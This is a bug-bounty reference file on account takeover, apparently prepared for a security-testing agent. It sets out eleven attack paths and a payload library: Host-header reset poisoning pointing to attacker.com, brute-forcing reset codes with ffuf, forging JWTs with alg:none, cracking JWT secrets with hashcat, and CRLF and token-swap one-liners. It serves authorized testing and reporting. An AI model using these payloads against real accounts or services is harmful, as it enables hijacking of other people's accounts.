# Account Takeover (ATO) — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. ATO is a DESTINATION class, not a single bug — each path below
> is a primitive that becomes Critical only when you demonstrate actual takeover of a SECOND
> account (test account B) you do not control, from attacker A's session/IP/device. Promote
> through the Exploitability Gate (AGENTS.md §10) before reporting. See also `mfa-bypass.md`,
> `auth-bypass.md`, `oauth.md`, `session-management.md`, `credential-attacks.md`.

## Attacker Model
11 distinct paths to ATO exist independent of each other; the highest-value work is CHAINING
a cheap primitive (IDOR, host-header, leaked token) into one of these paths rather than
treating ATO as its own vuln class to fuzz blindly.

## Testing Checklist — the 11 paths

1. **Password-reset poisoning (Host header)** — swap `Host`/`X-Forwarded-Host`/`X-Host`/`X-Forwarded-Server`
   to attacker-controlled domain on `POST /forgot-password`; confirm via OOB (Collaborator) that the
   reset link in the ACTUAL EMAIL (not just the reflected header) points to the attacker domain.
2. **Reset token leak via Referer / open redirect** — token in URL + page loads any cross-origin
   resource (analytics, fonts, CDN image) → full URL incl. token leaks via `Referer`.
3. **Predictable/weak reset tokens** — 6-digit numeric, timestamp-derived, or sequential; brute or
   diff multiple captured tokens for structure.
4. **Token no-expiry / reuse / cross-account** — request token, use it, reuse it again; request
   token#1 then token#2, check if #1 still valid; swap userid/email param to use B's token on A.
5. **Email change without re-auth** — `PUT /api/user/email` accepts new email with no current-password/OTP
   challenge and no confirm-to-old-address → trigger password reset to the new (attacker) address.
6. **JWT manipulation** — alg:none, RS256→HS256 key confusion (sign with JWKS public key as HMAC secret),
   weak-secret cracking, `kid` injection (path traversal / SQLi). Forged token must reach a PRIVILEGED
   endpoint as victim B — decoding/forging alone is not impact.
7. **Password change without step-up + login oracle** — change-password endpoint accepts no
   `current_password`/MFA AND a timing/length oracle on `/login` reveals a valid password without
   an existing session. Chain: stolen cookie (transient) + no-step-up change = persistent ATO.
8. **Social-recovery / security-question abuse** — low-entropy, often unthrottled; OSINT answers
   (pet name, birth city, school) before brute-forcing.
9. **SSO subdomain takeover at OAuth redirect_uri** — provider accepts `*.target.com` wildcards in
   redirect_uri + a dangling CNAME subdomain exists → claim it → host callback receiver → craft
   authorize URL → victim clicks → code/token lands on attacker-claimed host.
10. **Pre-account / unverified-account takeover** — victim's account exists pending/unverified
    (invite not accepted, signup email never confirmed) → attacker claims/attaches their email to
    that identity first → victim later completes SSO/OTP and inherits attacker-seeded state.
11. **Passwordless/magic-link abuse by identifier** — passwordless-signup/magic-login endpoint sets
    or resets a password / issues a session given ONLY an enumerable identifier (phone/email), no
    token step required.

## Technique / Payload Library

```bash
# Path 1 — Host-header reset poisoning
POST /forgot-password HTTP/1.1
Host: attacker.com
# or: X-Forwarded-Host / X-Host / X-Forwarded-Server: attacker.com
# or dual-Host smuggling: Host: target.com\r\nHost: attacker.com
email=victimB@company.com

# Path 3 — predictable reset code brute
ffuf -u "https://target.com/api/reset/verify" -X POST -H "Content-Type: application/json" \
  -d '{"email":"victimB@company.com","code":"FUZZ"}' -w <(seq -w 000000 999999) -mc 200 -fr "invalid" -t 5

# Path 6a — JWT alg:none
python3 -c "import jwt; print(jwt.encode({'sub':'victimB','role':'admin'}, key='', algorithm='none'))"
# Path 6b — RS256 -> HS256 key confusion: grab /.well-known/jwks.json, convert JWK->PEM,
# re-sign HS256 using that PEM's bytes as the HMAC secret
# Path 6c — weak secret: hashcat -a 0 -m 16500 token.jwt rockyou.txt

# Path 9 — SSO subdomain takeover
GET /oauth/authorize?client_id=...&redirect_uri=https://anything.target.com/cb&response_type=code
dig +short staging.target.com   # CNAME -> dangling heroku/s3/azure/gh-pages
```

### Raw bypass one-liners (skills2 ATO.md / reset-password checklist)
- Rest-token swap: `email=victim@gmail.com&token=$ATTACKER_TOKEN$` — use your own valid token against the victim's email param.
- CRLF in reset URL: `/resetPassword?0a%0dHost:attacker.tld` — also try `X-Host`/`True-Client-IP`/`X-Forwarded`.
- Token edge cases: remove token entirely, set to `0000000000`, `Null`/`nil`, or `[oldtoken1,oldtoken2]` array.
- Cross-domain token reuse: if the program runs multiple domains on the same underlying reset backend,
  a token minted on domain A sometimes validates on domain B.
- SQLi/wildcard bypass on the reset-verify query (`'`, `%`, `*`).
- Request-method / content-type juggling (GET↔POST↔PUT, json↔xml) on the reset endpoint.
- Unicode confusables in the email field to spoof a different-looking but equivalent address.
- Register the same email under a different TLD (`.eu`/`.net`) to see if the backend treats it as the same identity.
- Invite-flow abuse: invite a company email + inject an extra `password`/`pass` field in the invite request — some apps let the inviter set the invitee's initial password.

### Pre-account takeover (classic pattern)
Register with an email WITHOUT verifying it → register again via a 3rd-party method (e.g. "Sign up
with Google") using the SAME email → app links the two accounts on email match → log in with your
set password, check if you now see data pulled in via the Google-linked identity.

### ATO Severity Gate
- **Critical** — zero/low victim interaction: Host-header reset poisoning, JWT forgery to victim
  endpoint, lax-redirect_uri auth-code theft, IDOR-driven email change → reset.
- **High** — one email click OR a pre-existing session/cookie required.
- **Medium** — requires phishing + active user interaction.
- **Low** — attacker must be MitM, or only self-account impact.

## Known False-Positive Patterns
- A 400 or "no longer available" response can still mean the cross-user action SUCCEEDED server-side
  (Facebook delete-video class bug) — always verify the side effect on the victim object, not the HTTP body.
- A redirect_uri that merely *reflects* an off-origin value but routes the code exchange through a
  server-pinned callback is NOT exploitable — confirm the code/token actually lands on the attacker host (OOB).
- Rate-limit-only findings on `/forgot-password` are routinely rejected by mature programs — the
  reportable impact is token predictability/guessing, not request flooding alone.
- JSON-parse OAuth/AADSTS error bodies, never substring-match — `"access_token"` can appear inside a
  CA-claims-challenge JSON without a real token being issued.

## Evidence Requirements
Two accounts (attacker A, victim B you control for testing), full request/response pair proving the
reset/email-change/token-forge, and proof the SECOND account was actually taken over (not just a
theoretical path). OOB confirmation (Collaborator) for any email/host-header-leak step.

## Related Writeups
- `clickjacking-ui-redressing-attack-account-takeover-with-clickjacking.md`
- `cors-related-issues-cors-misconfiguration-account-takeover-out-of-scope-to-grab.md`
- `cors-related-issues-full-account-takeover-through-cors-with-connection-sockets.md`
- `cross-site-request-forgery-csrf-4x-chained-csrfs-chained-for-account-takeover.md`
- `cross-site-request-forgery-csrf-account-takeover-using-csrf-json-based.md`
- `cross-site-request-forgery-csrf-account-takeover-via-csrf.md`
- `cross-site-request-forgery-csrf-csrf-account-takeover-exlpained-automated-manual.md`
- `cross-site-request-forgery-csrf-csrf-to-account-takeover.md`
- hacktricks reference cited in-source: OAuth-to-account-takeover, weak-cryptography-in-password-reset

## Sources
skills2/Acount takeover/ATO.md, skills2/hunt-ato/SKILL.md, skills2/reset password/reset_password_checklist.md, writeups/index.md
